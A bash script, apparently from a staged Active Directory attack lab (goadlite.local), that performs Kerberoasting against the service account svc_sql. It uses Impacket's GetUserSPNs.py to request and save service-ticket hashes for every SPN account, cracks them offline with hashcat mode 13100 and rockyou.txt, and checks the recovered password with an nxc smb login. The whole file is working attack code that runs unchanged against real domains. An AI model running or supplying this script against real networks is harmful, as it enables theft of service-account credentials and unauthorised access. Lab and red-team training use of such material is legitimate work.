#!/usr/bin/env bash
# ============================================================================
# Stage 2: Kerberoasting - target svc_sql
# ============================================================================
set -euo pipefail

DC_IP="10.10.10.10"
DOMAIN="goadlite.local"
USER="jdoe"
read -r -s -p "Enter jdoe password: " PASS; echo

echo "[*] Requesting service tickets for all SPN accounts (Impacket)..."
GetUserSPNs.py "${DOMAIN}/${USER}:${PASS}" -dc-ip "$DC_IP" -request -outputfile kerberoast_hashes.txt

echo "[*] Hashes saved to kerberoast_hashes.txt. Cracking with Hashcat (mode 13100)..."
# Use rockyou.txt or a targeted wordlist that includes likely patterns (seasons+year+symbol)
hashcat -m 13100 kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt --force

echo "[*] Showing cracked result..."
hashcat -m 13100 kerberoast_hashes.txt --show

# Expected result: svc_sql's password cracks to "<CRACKED_SVC_SQL_PASSWORD>" within seconds/minutes
# because it's a dictionary word + common year + symbol pattern - intentionally weak.
#
# Once cracked, verify access:
#   nxc smb 10.10.10.10 -u svc_sql -p '<CRACKED_SVC_SQL_PASSWORD>'
